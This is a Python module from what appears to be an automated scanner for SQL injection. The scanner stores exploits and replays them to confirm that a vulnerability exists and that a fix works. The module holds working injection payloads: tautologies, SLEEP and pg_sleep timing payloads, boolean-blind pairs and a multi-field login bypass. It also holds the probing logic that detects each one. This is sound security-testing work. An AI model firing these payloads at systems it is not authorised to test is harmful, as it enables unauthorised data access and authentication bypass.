"""SQL injection. Deterministic signals (any one counts):
  1. rows: a benign value returns an empty JSON list, the payload returns rows
  2. status: a benign value is rejected (4xx), the payload is accepted (2xx) - login-bypass style
  3. error: the payload makes the server 500 AND the body leaks SQL error text (a bare 500 is not enough)
  4. boolean: a TRUE and a FALSE tautology payload produce different responses, and exactly one of them has the
     same shape (status + row count, or exact body) as a benign baseline - works with no error text and no timing
     side channel (the case timing-based blind SQLi misses on SQLite, which has no SLEEP()).
  5. login-bypass: same TRUE payload, but also injected into every co-located field at once (see ctx["others"]),
     for logins where touching only one field is not enough (operator-precedence tautology across both fields).

Exploit specs are plain dicts so they can be stored and replayed later with no LLM.
Every playbook module exposes: NAME, LABEL, PAYLOADS, make_exploit, probe, replay.
"""
import httpx

from .base import ctx_of, send, slower, with_ctx

NAME, LABEL = "sqli", "SQL injection"
BENIGN = "zz-no-such-user-zz"
PAYLOADS = ["' OR '1'='1", "' OR 1=1 --", '" OR "1"="1', "'"]
# blind: needs a database with a sleep function (MySQL SLEEP, Postgres pg_sleep); SQLite has none, hence the
# boolean-based BLIND payloads below, which work on any database.
TIMED = ["' AND SLEEP(3)-- ", "' OR SLEEP(3)-- ", "1 AND SLEEP(3)", "'; SELECT pg_sleep(3)--", "1; SELECT pg_sleep(3)"]
PAYLOADS += TIMED
DEFAULT_PAYLOAD = PAYLOADS[0]
TRUE_PAYLOAD = "' OR '1'='1' -- "
FALSE_PAYLOAD = "' AND '1'='2' -- "
BLIND = [TRUE_PAYLOAD]  # single PAYLOADS entry that routes to _boolean_signal + _login_bypass (see probe/replay)
PAYLOADS += BLIND
# SQL-specific only: bare "syntax error" / "unterminated" also appear in shell and JSON parser errors (a false positive seen on a
# command-injection route)
SQL_ERRORS = ("sqlite", "sql syntax", "sqlstate", "sqlalchemy", "psycopg", "mysql", "mariadb", "ora-0", "pg_query", "syntax error at or near",
              "unrecognized token", "unclosed quotation mark", "unterminated quoted string at or near", "near \"", "odbc")


def make_exploit(route="/user", param="name", payload=DEFAULT_PAYLOAD, legit="alice", cfg=None, ctx=None):
    return with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit}, ctx)


def _rows(r):
    try:
        d = r.json()
    except ValueError:
        return None
    if isinstance(d, dict):  # {"result": [...]}, {"data": {"items": [...]}}: count rows in the lists it wraps
        lists = [v for v in d.values() if isinstance(v, list)] + [x for v in d.values() if isinstance(v, dict)
                                                                   for x in v.values() if isinstance(x, list)]
        return sum(len(x) for x in lists) if lists else None
    return len(d) if isinstance(d, list) else None


def _signal(b, a) -> str | None:
    rb, ra = _rows(b), _rows(a)
    if rb == 0 and ra and ra > 0:
        return "rows"
    if 400 <= b.status_code < 500 and 200 <= a.status_code < 300:
        return "status"
    if a.status_code >= 500 and b.status_code < 500 and any(k in a.text.lower() for k in SQL_ERRORS):
        return "error"
    return None


def _shape(r):
    """Status + row count when the body is JSON rows, else status + the exact text. Used only to compare a
    TRUE and a FALSE payload response to each other and to a benign baseline - never two arbitrary inputs."""
    rows = _rows(r)
    return (r.status_code, rows, None if rows is not None else r.text)


def _boolean_signal(benign, true_r, false_r) -> bool:
    """Boolean-blind proof: a TRUE and a FALSE tautology must land on *different* response shapes, and exactly
    one of them must match the benign baseline (which matches nothing real) - not just any two different-looking
    responses, which any two distinct input strings can produce on a clean app too. If neither matches benign,
    or both do, there is no signal."""
    bs = _shape(benign)
    return (_shape(true_r) == bs) != (_shape(false_r) == bs)


def _login_bypass(base, route, param, b, c) -> bool:
    """Login-shaped routes: a tautology in one field can be defeated by an untouched sibling field (e.g. a
    comment-stripping filter, or a password check the SQL for the other field still enforces), so also inject
    the same payload into every co-located field (ctx["others"]) at once - the classic
    `' OR '1'='1' AND password=` style bypass across both fields via operator precedence. No-op when there is no
    sibling field (ctx["others"] empty): identical to the single-field case already tried.
    shortcut: only ever injects the SAME payload into every field; a login needing distinct payloads per field,
    or a password checked in application code rather than SQL, is still missed."""
    others = c.get("others") or {}
    if not others:
        return False
    a = send(base, route, param, DEFAULT_PAYLOAD, method=c.get("method", "GET"), loc=c.get("loc", "query"),
             others={k: DEFAULT_PAYLOAD for k in others})
    return _signal(b, a) is not None


def probe(base: str, route: str, param: str, cfg=None, ctx=None) -> str:
    """Cheap check, no LLM: candidate | clean | skipped."""
    c = ctx or {}
    try:
        b = send(base, route, param, BENIGN, **c)
        if b.status_code >= 500:
            return "skipped"
        for p in PAYLOADS:
            if p in TIMED:
                if slower(base, route, param, BENIGN, p, c):
                    return "candidate"
            elif p in BLIND:
                a = send(base, route, param, p, **c)
                if _signal(b, a) or _boolean_signal(b, a, send(base, route, param, FALSE_PAYLOAD, **c)) \
                        or _login_bypass(base, route, param, b, c):
                    return "candidate"
            elif _signal(b, send(base, route, param, p, **c)):
                return "candidate"
        return "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base: str, exploit: dict, cfg=None) -> dict:
    """exploited=True means the vulnerability is present. legit_ok guards against 'fixes' that break the route."""
    c, r, p = ctx_of(exploit), exploit["route"], exploit["param"]
    if exploit["payload"] in TIMED:
        legit = send(base, r, p, exploit["legit"], **c)
        hit = slower(base, r, p, BENIGN, exploit["payload"], c)
        return {"exploited": hit, "legit_ok": legit.status_code < 400 and len(legit.text) > 0,
                "summary": f"signal={'time' if hit else None}, legit={legit.status_code}"}
    if exploit["payload"] in BLIND:
        b = send(base, r, p, BENIGN, **c)
        a = send(base, r, p, exploit["payload"], **c)
        legit = send(base, r, p, exploit["legit"], **c)
        sig = _signal(b, a)
        boolean_hit = _boolean_signal(b, a, send(base, r, p, FALSE_PAYLOAD, **c))
        login_hit = _login_bypass(base, r, p, b, c)
        which = sig or ("boolean" if boolean_hit else None) or ("login-bypass" if login_hit else None)
        legit_rows = _rows(legit)
        legit_ok = legit.status_code < 400 and (legit_rows > 0 if legit_rows is not None else len(legit.text) > 0)
        return {"exploited": which is not None, "legit_ok": legit_ok,
                "summary": f"signal={which}, benign={b.status_code}, payload={a.status_code}, legit={legit.status_code}"}
    b, a, legit = (send(base, r, p, v, **c) for v in (BENIGN, exploit["payload"], exploit["legit"]))
    sig = _signal(b, a)
    legit_rows = _rows(legit)
    legit_ok = legit.status_code < 400 and (legit_rows > 0 if legit_rows is not None else len(legit.text) > 0)
    return {"exploited": sig is not None, "legit_ok": legit_ok,
            "summary": f"signal={sig}, benign={b.status_code}, payload={a.status_code}, legit={legit.status_code}"}
